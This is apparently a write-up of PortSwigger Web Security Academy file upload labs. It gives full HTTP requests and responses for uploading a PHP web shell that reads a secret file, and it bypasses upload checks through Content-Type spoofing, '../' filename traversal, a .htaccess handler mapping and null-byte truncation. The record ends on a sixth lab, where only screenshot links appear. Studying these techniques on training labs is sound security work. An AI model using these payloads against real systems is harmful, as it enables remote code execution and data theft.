# File Upload Vulnerabilities - PortSwigger Web Security Academy

![File Upload Vulnerabilities](images/overview/file-upload.png)

﷽

## Concept

File upload vulnerabilities arise when an application allows users to upload files without sufficient validation of the file type, content, or name. Attackers can upload web shells (e.g. PHP scripts) to achieve remote code execution, or use path traversal in the filename to write files outside the intended directory. Bypasses include manipulating the `Content-Type` header, abusing extension blacklists, using obfuscated or double extensions, null byte injection, and polyglot files that are both valid images and executable scripts.

Prevention involves strict allowlisting of file extensions and MIME types, storing uploads outside the web root, renaming uploaded files, disabling script execution in upload directories, and validating file contents (not just headers).

---

<details>
<summary>1. Remote code execution via web shell upload</summary>

**Screenshots:**

![Login](images/01-remote-code-execution-via-web-shell-upload/01-login.png)
![My Account](images/01-remote-code-execution-via-web-shell-upload/02-my-account.png)
![Payload in nvim](images/01-remote-code-execution-via-web-shell-upload/03-payload-nvim.png)
![File picker](images/01-remote-code-execution-via-web-shell-upload/04-file-picker.png)
![Avatar uploaded](images/01-remote-code-execution-via-web-shell-upload/05-avatar-uploaded.png)
![Uploaded message](images/01-remote-code-execution-via-web-shell-upload/06-uploaded-message.png)
![Burp history](images/01-remote-code-execution-via-web-shell-upload/07-burp-history.png)
![Repeater request](images/01-remote-code-execution-via-web-shell-upload/08-repeater-request.png)
![My account view](images/01-remote-code-execution-via-web-shell-upload/09-my-account-view.png)
![Burp response](images/01-remote-code-execution-via-web-shell-upload/10-burp-response.png)
![Submit solution](images/01-remote-code-execution-via-web-shell-upload/11-submit-solution.png)
![Completed](images/01-remote-code-execution-via-web-shell-upload/12-completed.png)

The lab has an avatar upload feature at `/my-account/avatar` that saves files to `avatars/` without restricting file type. A PHP web shell can be uploaded and executed directly.

Payload (`remote-code-execution-via-web-shell-upload.php`):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Upload request:

```http
POST /my-account/avatar HTTP/2
Host: 0a5d00f3048ee3e98052fdc2007a0019.web-security-academy.net
Cookie: session=60GEQGEeMmMKakTwx2pLD2UD4q4kn2yD
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=---geckoformboundary676aSbaa45b220547+32db25db4cde31
Content-Length: 565
Origin: https://0a5d00f3048ee3e98052fdc2007a0019.web-security-academy.net
Referer: https://0a5d00f3048ee3e98052fdc2007a0019.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary676aSbaa45b220547+32db25db4cde31
Content-Disposition: form-data; name="avatar"; filename="remote-code-execution-via-web-shell-upload.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary676aSbaa45b220547+32db25db4cde31--
```

Response:

```
HTTP/2 200 OK
Date: Sat, 05 Dec 2026 15:27:42 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

The file avatars/remote-code-execution-via-web-shell-upload.php has been uploaded.
```

Accessing the uploaded shell:

```http
GET /files/avatars/remote-code-execution-via-web-shell-upload.php HTTP/2
Host: 0a5d00f3048ee3e98052fdc2007a0019.web-security-academy.net
Cookie: session=60GaqcEeMnlKakTwx2pLo2UD4q4kn2vd
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sat, 05 Dec 2026 15:27:42 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

FFOH6vezal1FjITrBTREj6zuRo4hYQ9)
```

The secret `FFOH6vezal1FjITrBTREj6zuRo4hYQ9)` — PHP web shell executed, arbitrary file read confirmed.



Root cause: Avatar upload saves files without restricting file type; an uploaded PHP web shell is executed directly by the server.
</details>

---

<details>
<summary>2. Web shell upload via Content-Type restriction bypass</summary>

**Screenshots:**

![Login](images/02-web-shell-upload-via-content-type-restriction-bypass/01-login.png)
![My Account](images/02-web-shell-upload-via-content-type-restriction-bypass/02-my-account.png)
![File picker](images/02-web-shell-upload-via-content-type-restriction-bypass/03-file-picker.png)
![My Account](images/02-web-shell-upload-via-content-type-restriction-bypass/04-my-account.png)
![Upload rejected](images/02-web-shell-upload-via-content-type-restriction-bypass/05-upload-rejected.png)
![Burp history](images/02-web-shell-upload-via-content-type-restriction-bypass/06-burp-history.png)
![Repeater](images/02-web-shell-upload-via-content-type-restriction-bypass/07-repeater.png)
![Repeater 2](images/02-web-shell-upload-via-content-type-restriction-bypass/08-repeater-2.png)
![Get file](images/02-web-shell-upload-via-content-type-restriction-bypass/09-get-file.png)
![Submit](images/02-web-shell-upload-via-content-type-restriction-bypass/10-submit.png)
![Completed](images/02-web-shell-upload-via-content-type-restriction-bypass/11-completed.png)

The lab restricts uploads by `Content-Type`, allowing only `image/jpeg` and `image/png`. Uploading a `.php` file with `Content-Type: application/x-php` is rejected:

```
Sorry, file type application/x-php is not allowed
Only image/jpeg and image/png are allowed
```

Bypassing the restriction by changing the `Content-Type` to `image/jpeg` while keeping the `.php` filename:

```http
POST /my-account/avatar HTTP/2
Host: 0ab100sbo3s6fa2881fecS5f001900c6.web-security-academy.net
Cookie: session=657hcmauvDbauvwCsZhOesZeOyFTngiG
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary6aald414e8c6d1cSb60a617f66988
Content-Length: 565
Origin: https://0ab100sbo3s6fa2881fecS5f001900c6.web-security-academy.net
Referer: https://0ab100sbo3s6fa2881fecS5f001900c6.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary6aald414e8c6d1cSb60a617f66988
Content-Disposition: form-data; name="avatar"; filename="remote-code-execution-via-web-shell-upload.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary6aald414e8c6d1cSb60a617f66988
Content-Disposition: form-data; name="user"

wiener
------geckoformboundary6aald414e8c6d1cSb60a617f66988
Content-Disposition: form-data; name="csrf"

pD4RQXU2SOnbEMMKIWw1sDKZAeHGHSRWL
------geckoformboundary6aald414e8c6d1cSb60a617f66988--
```

Response:

```
HTTP/2 200 OK
Date: Sat, 05 Dec 2026 17:51:13 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 167

The file avatars/remote-code-execution-via-web-shell-upload.php has been uploaded.
```

Accessing the shell:

```http
GET /files/avatars/remote-code-execution-via-web-shell-upload.php HTTP/2
Host: 0ab100sbo3s6fa2881fecS5f001900c6.web-security-academy.net
Cookie: session=657hcmauvDbauvwCsZhOesZeOyFTngiG
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sat, 05 Dec 2026 17:52:14 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

4QVSVDyOngjuvryuLYKDyzpv9akSi9yg
```

The secret `4QVSVDyOngjuvryuLYKDyzpv9akSi9yg` — Content-Type bypass confirmed, `.php` served as PHP.



Root cause: File type validated by the Content-Type header only, which is easily spoofed by the client.
</details>

---

<details>
<summary>3. Web shell upload via path traversal</summary>

**Screenshots:**

![Login](images/03-web-shell-upload-via-path-traversal/01-login.png)
![My Account](images/03-web-shell-upload-via-path-traversal/02-my-account.png)
![Payload folder](images/03-web-shell-upload-via-path-traversal/03-payload-folder.png)
![First upload avatar dir](images/03-web-shell-upload-via-path-traversal/04-first-upload-avatar-dir.png)
![HTTP history](images/03-web-shell-upload-via-path-traversal/05-http-history.png)
![Repeater POST avatar](images/03-web-shell-upload-via-path-traversal/06-repeater-post-avatar.png)
![Request body filename](images/03-web-shell-upload-via-path-traversal/07-request-body-filename.png)
![Lab not done](images/03-web-shell-upload-via-path-traversal/08-lab-not-done.png)
![Uploaded collect-secret](images/03-web-shell-upload-via-path-traversal/09-uploaded-collect-secret.png)
![HTTP history 2](images/03-web-shell-upload-via-path-traversal/10-http-history-2.png)
![Payload editor](images/03-web-shell-upload-via-path-traversal/11-payload-editor.png)
![Filename traversal](images/03-web-shell-upload-via-path-traversal/12-filename-traversal.png)
![Response not found](images/03-web-shell-upload-via-path-traversal/13-response-not-found.png)
![Decoder](images/03-web-shell-upload-via-path-traversal/14-decoder.png)
![Repeater traversal upload](images/03-web-shell-upload-via-path-traversal/15-repeater-traversal-upload.png)
![Get files collect-secret](images/03-web-shell-upload-via-path-traversal/16-get-files-collect-secret.png)
![My account avatar](images/03-web-shell-upload-via-path-traversal/17-my-account-avatar.png)
![404 not found](images/03-web-shell-upload-via-path-traversal/18-404-not-found.png)
![Secret extracted](images/03-web-shell-upload-via-path-traversal/19-secret-extracted.png)
![My account](images/03-web-shell-upload-via-path-traversal/20-my-account.png)
![Secret retrieved via path traversal web shell](images/03-web-shell-upload-via-path-traversal/21-lab-completed.png)

The lab writes uploaded avatars to the `avatars/` directory but does not sanitize the filename, allowing directory traversal via `../`.

Payload (`collect-secret.php`):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

First attempt writing directly to `avatars/` (file ends up in wrong location / not accessible):

```http
POST /my-account/avatar HTTP/2
Host: 0a9f007e035d30d281290797007f00e6.web-security-academy.net
Cookie: session=kkqDmwurJfYwYK19xXNSgSjbWtiao2bo
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary92293ef47803a1c67415926a676333c0
Content-Length: 565
Origin: https://0a9f007e035d30d281290797007f00e6.web-security-academy.net
Referer: https://0a9f007e035d30d281290797007f00e6.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary92293ef47803a1c67415926a676333c0
Content-Disposition: form-data; name="avatar"; filename="remote-code-execution-via-web-shell-upload.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary92293ef47803a1c67415926a676333c0
Content-Disposition: form-data; name="user"

wiener
------geckoformboundary92293ef47803a1c67415926a676333c0
Content-Disposition: form-data; name="csrf"

hxZ92HLFIEUOZaYMedyTSrJziEW2i3eM
------geckoformboundary92293ef47803a1c67415926a676333c0--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 09:13:33 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 167

The file avatars/remote-code-execution-via-web-shell-upload.php has been uploaded.
```

Using path traversal in the filename (`../collect-secret.php`) to write to the web root:

```http
POST /my-account/avatar HTTP/2
Host: 0a9f007e035d30d281290797007f00e6.web-security-academy.net
Cookie: session=kkqDmwurJfYwYK19xXNSgSjbWtiao2bo
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundaryf93d7cfae7a4e962e40b7bb7955b6
Content-Length: 538
Origin: https://0a9f007e035d30d281290797007f00e6.web-security-academy.net
Referer: https://0a9f007e035d30d281290797007f00e6.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundaryf93d7cfae7a4e962e40b7bb7955b6
Content-Disposition: form-data; name="avatar"; filename="../collect-secret.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundaryf93d7cfae7a4e962e40b7bb7955b6
Content-Disposition: form-data; name="user"

wiener
------geckoformboundaryf93d7cfae7a4e962e40b7bb7955b6
Content-Disposition: form-data; name="csrf"

hxZ92HLFIEUOZaYMedyTSrJziEW2i3eM
------geckoformboundaryf93d7cfae7a4e962e40b7bb7955b6--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 09:26:41 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 142

The file avatars/../collect-secret.php has been uploaded.
```

Decoding `%2F` for `/` in the path traversal (Burp Decoder):

```
%2F → /
```

Accessing the shell:

```http
GET /files/collect-secret.php HTTP/2
Host: 0a9f007e035d30d281290797007f00e6.web-security-academy.net
Cookie: session=kkqDmwurJfYwYK19xXNSgSjbWtiao2bo
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 09:28:04 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

qga4KNUakMojyLXEOONQEU7StOQRePZX
```

The secret `qga4KNUakMojyLXEOONQEU7StOQRePZX` — path traversal in filename writes shell outside `avatars/`.



Root cause: Filename not sanitized; ../ in the filename writes the uploaded file outside the intended directory.
</details>

---

<details>
<summary>4. Web shell upload via extension blacklist bypass</summary>

**Screenshots:**

![Login](images/04-web-shell-upload-via-extension-blacklist-bypass/01-login.png)
![My Account](images/04-web-shell-upload-via-extension-blacklist-bypass/02-my-account.png)
![Payload folder](images/04-web-shell-upload-via-extension-blacklist-bypass/03-payload-folder.png)
![My Account 2](images/04-web-shell-upload-via-extension-blacklist-bypass/04-my-account-2.png)
![PHP not allowed](images/04-web-shell-upload-via-extension-blacklist-bypass/05-php-not-allowed.png)
![HTTP history](images/04-web-shell-upload-via-extension-blacklist-bypass/06-http-history.png)
![Repeater POST php](images/04-web-shell-upload-via-extension-blacklist-bypass/07-repeater-post-php.png)
![htaccess upload](images/04-web-shell-upload-via-extension-blacklist-bypass/08-htaccess-upload.png)
![Get htaccess](images/04-web-shell-upload-via-extension-blacklist-bypass/09-get-htaccess.png)
![403 forbidden](images/04-web-shell-upload-via-extension-blacklist-bypass/10-403-forbidden.png)
![Upload 133t](images/04-web-shell-upload-via-extension-blacklist-bypass/11-upload-133t.png)
![Get 133t](images/04-web-shell-upload-via-extension-blacklist-bypass/12-get-133t.png)
![Secret](images/04-web-shell-upload-via-extension-blacklist-bypass/13-secret.png)
![Answer submit](images/04-web-shell-upload-via-extension-blacklist-bypass/14-answer-submit.png)
![Secret retrieved via extension blacklist bypass](images/04-web-shell-upload-via-extension-blacklist-bypass/15-lab-completed.png)

The lab blacklists `.php` extensions. Uploading `collect-secret.php` is rejected:

```
Sorry, php files are not allowed
Sorry, there was an error uploading your file.
```

Bypass via `.htaccess` to map a non-blacklisted extension to the PHP handler. Uploading `.htaccess`:

```http
POST /my-account/avatar HTTP/2
Host: 0a580076040d91088020f8020062009c.web-security-academy.net
Cookie: session=7g0TNxkSq2I7ZgUkyvuS2hhe4GKONhrk
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary9fb3f25f3cOecf9715a6e20423bb8
Content-Length: 503
Origin: https://0a580076040d91088020f8020062009c.web-security-academy.net
Referer: https://0a580076040d91088020f8020062009c.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary9fb3f25f3cOecf9715a6e20423bb8
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .133t
------geckoformboundary9fb3f25f3cOecf9715a6e20423bb8--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:02:50 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 130

The file avatars/.htaccess has been uploaded.
```

Accessing `.htaccess` returns 403 Forbidden (direct access blocked), but the directive is now active:

```http
GET /files/avatars/.htaccess HTTP/2
Host: 0a580076040d91088020f8020062009c.web-security-academy.net
Cookie: session=7g0TNxkSq2I7ZgUkyvuS2hhe4GKONhrk
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 403 Forbidden
Date: Sun, 06 Dec 2026 10:04:08 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=iso-8859-1
X-Frame-Options: SAMEORIGIN
Content-Length: 277

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html>
<head>
<title>403 Forbidden</title>
</head>
<body>
<h1>Forbidden</h1>
<p>You don't have permission to access this resource.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 6a2b15bb3f00 Port 80</address>
</body>
</html>
```

Uploading a shell with the `.133t` extension (not blacklisted, now handled as PHP):

```http
POST /my-account/avatar HTTP/2
Host: 0a580076040d91088020f8020062009c.web-security-academy.net
Cookie: session=7g0TNxkSq2I7ZgUkyvuS2hhe4GKONhrk
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary9fb3f25f3cOecf9715a6e20423bb8
Content-Length: 536
Origin: https://0a580076040d91088020f8020062009c.web-security-academy.net
Referer: https://0a580076040d91088020f8020062009c.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary9fb3f25f3cOecf9715a6e20423bb8
Content-Disposition: form-data; name="avatar"; filename="collect-secret.133t"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary9fb3f25f3cOecf9715a6e20423bb8
Content-Disposition: form-data; name="user"

wiener
------geckoformboundary9fb3f25f3cOecf9715a6e20423bb8--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:06:10 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 140

The file avatars/collect-secret.133t has been uploaded.
```

Accessing the shell:

```http
GET /files/avatars/collect-secret.133t HTTP/2
Host: 0a580076040d91088020f8020062009c.web-security-academy.net
Cookie: session=7g0TNxkSq2I7ZgUkyvuS2hhe4GKONhrk
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:06:38 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

bwhiasFen7Jrkyg95mIRTUGERSSPqLIE4
```

The secret `bwhiasFen7Jrkyg95mIRTUGERSSPqLIE4` — `.htaccess` maps `.133t` to PHP handler, blacklist bypassed.



Root cause: Extension blacklist bypassed via .htaccess mapping a non-blacklisted extension to the PHP handler.
</details>

---

<details>
<summary>5. Web shell upload via obfuscated file extension</summary>

**Screenshots:**

![Login](images/05-web-shell-upload-via-obfuscated-file-extension/01-login.png)
![My Account](images/05-web-shell-upload-via-obfuscated-file-extension/02-my-account.png)
![Payload folder](images/05-web-shell-upload-via-obfuscated-file-extension/03-payload-folder.png)
![My Account 2](images/05-web-shell-upload-via-obfuscated-file-extension/04-my-account-2.png)
![JPG PNG only](images/05-web-shell-upload-via-obfuscated-file-extension/05-jpg-png-only.png)
![HTTP history](images/05-web-shell-upload-via-obfuscated-file-extension/06-http-history.png)
![Repeater POST php](images/05-web-shell-upload-via-obfuscated-file-extension/07-repeater-post-php.png)
![Upload php.jpg](images/05-web-shell-upload-via-obfuscated-file-extension/08-upload-php-jpg.png)
![Get php.jpg](images/05-web-shell-upload-via-obfuscated-file-extension/09-get-php-jpg.png)
![Not executed](images/05-web-shell-upload-via-obfuscated-file-extension/10-not-executed.png)
![ASCII table](images/05-web-shell-upload-via-obfuscated-file-extension/11-ascii-table.png)
![Upload nullbyte](images/05-web-shell-upload-via-obfuscated-file-extension/12-upload-nullbyte.png)
![Get php](images/05-web-shell-upload-via-obfuscated-file-extension/13-get-php.png)
![Secret](images/05-web-shell-upload-via-obfuscated-file-extension/14-secret.png)
![My account 3](images/05-web-shell-upload-via-obfuscated-file-extension/15-my-account-3.png)
![Secret retrieved via obfuscated file extension](images/05-web-shell-upload-via-obfuscated-file-extension/16-lab-completed.png)

The lab allows only `image/jpeg` and `image/png` extensions. Uploading `collect-secret.php.jpg` passes the extension check but is served as an image (not executed as PHP):

```http
POST /my-account/avatar HTTP/2
Host: 0acd006a03b932a8818408c300e60076.web-security-academy.net
Cookie: session=axpj8RSMVErlYS4S9eVRRt131odadnho
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary3c157071ac984f69e3335aSbo306515
Content-Length: 541
Origin: https://0acd006a03b932a8818408c300e60076.web-security-academy.net
Referer: https://0acd006a03b932a8818408c300e60076.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary3c157071ac984f69e3335aSbo306515
Content-Disposition: form-data; name="avatar"; filename="collect-secret.php.jpg"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary3c157071ac984f69e3335aSbo306515--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:43:39 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 143

The file avatars/collect-secret.php.jpg has been uploaded.
```

Accessing `collect-secret.php.jpg` serves it as `image/jpeg` and the PHP is not executed:

```http
GET /files/avatars/collect-secret.php.jpg HTTP/2
Host: 0acd006a03b932a8818408c300e60076.web-security-academy.net
Cookie: session=axpj8RSMVErlYS4S9eVRRt131odadnho
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:44:42 GMT
Server: Apache/2.4.41 (Ubuntu)
Last-Modified: Sun, 06 Dec 2026 10:43:39 GMT
ETag: "38-661f4ace4ifso1"
Accept-Ranges: bytes
Content-Type: image/jpeg
X-Frame-Options: SAMEORIGIN
Content-Length: 56

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Using a null byte (`%00`) to truncate the `.jpg` extension so the file is saved as `collect-secret.php`:

```
ASCII null byte: NUL = 0x00 = %00
```

```http
POST /my-account/avatar HTTP/2
Host: 0acd006a03b932a8818408c300e60076.web-security-academy.net
Cookie: session=axpj8RSMVErlYS4S9eVRRt131odadnho
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary3c157071ac984f69e3335aSbo306515
Content-Length: 544
Origin: https://0acd006a03b932a8818408c300e60076.web-security-academy.net
Referer: https://0acd006a03b932a8818408c300e60076.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary3c157071ac984f69e3335aSbo306515
Content-Disposition: form-data; name="avatar"; filename="collect-secret.php%00.jpg"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------geckoformboundary3c157071ac984f69e3335aSbo306515--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:46:06 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 139

The file avatars/collect-secret.php has been uploaded.
```

Accessing the shell:

```http
GET /files/avatars/collect-secret.php HTTP/2
Host: 0acd006a03b932a8818408c300e60076.web-security-academy.net
Cookie: session=axpjBRSMVErlYS4s9eVRRt13Lod4dmho
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 10:46:46 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 32

YWHKf8k6VLtGM7VGMz7ZxrkCLrBEgbwV
```

The secret `YWHKf8k6VLtGM7VGMz7ZxrkCLrBEgbwV` — null byte `%00` truncates `.jpg`, file saved as `.php`.



Root cause: Extension check bypassed via null byte truncation or double extension, allowing PHP execution despite image-only policy.
</details>

---

<details>
<summary>6. Remote code execution via polyglot web shell upload</summary>

**Screenshots:**

![Login](images/06-remote-code-execution-via-polyglot-web-shell-upload/01-login.png)
![My Account](images/06-remote-code-execution-via-polyglot-web-shell-upload/02-my-account.png)
![Payload folder](images/06-remote-code-execution-via-polyglot-web-shell-upload/03-payload-folder.png)
![Lab not done](images/06-remote-code-execution-via-polyglot-web-shell-upload/04-lab-not-done.png)
![Upload php.jpg error](images/06-remote-code-execution-via-polyglot-web-shell-upload/05-upload-phpjpg-error.png)
![HTTP history](images/06-remote-code-execution-via-polyglot-web-shell-upload/06-http-history.png)
![Repeater post rce](images/06-remote-code-execution-via-polyglot-web-shell-upload/07-repeater-post-rce.png)
![Polyglot research](images/06-remote-code-execution-via-polyglot-web-shell-upload/08-polyglot-research.png)
![File manager rce jpg](images/06-remote-code-execution-via-polyglot-web-shell-upload/09-file-manager-rce-jpg.png)
![My account 2](images/06-remote-code-execution-via-polyglot-web-shell-upload/10-my-account-2.png)
![Upload rce jpg](images/06-remote-code-execution-via-polyglot-web-shell-upload/11-upload-rce-jpg.png)
![Post rce jpg](images/06-remote-code-execution-via-polyglot-web-shell-upload/12-post-rce-jpg.png)
![Upload rce php polyglot](images/06-remote-code-execution-via-polyglot-web-shell-upload/13-upload-rce-php-polyglot.png)
![Get rce php](images/06-remote-code-execution-via-polyglot-web-shell-upload/14-get-rce-php.png)
![Command id](images/06-remote-code-execution-via-polyglot-web-shell-upload/15-command-id.png)
![Command passwd](images/06-remote-code-execution-via-polyglot-web-shell-upload/16-command-passwd.png)
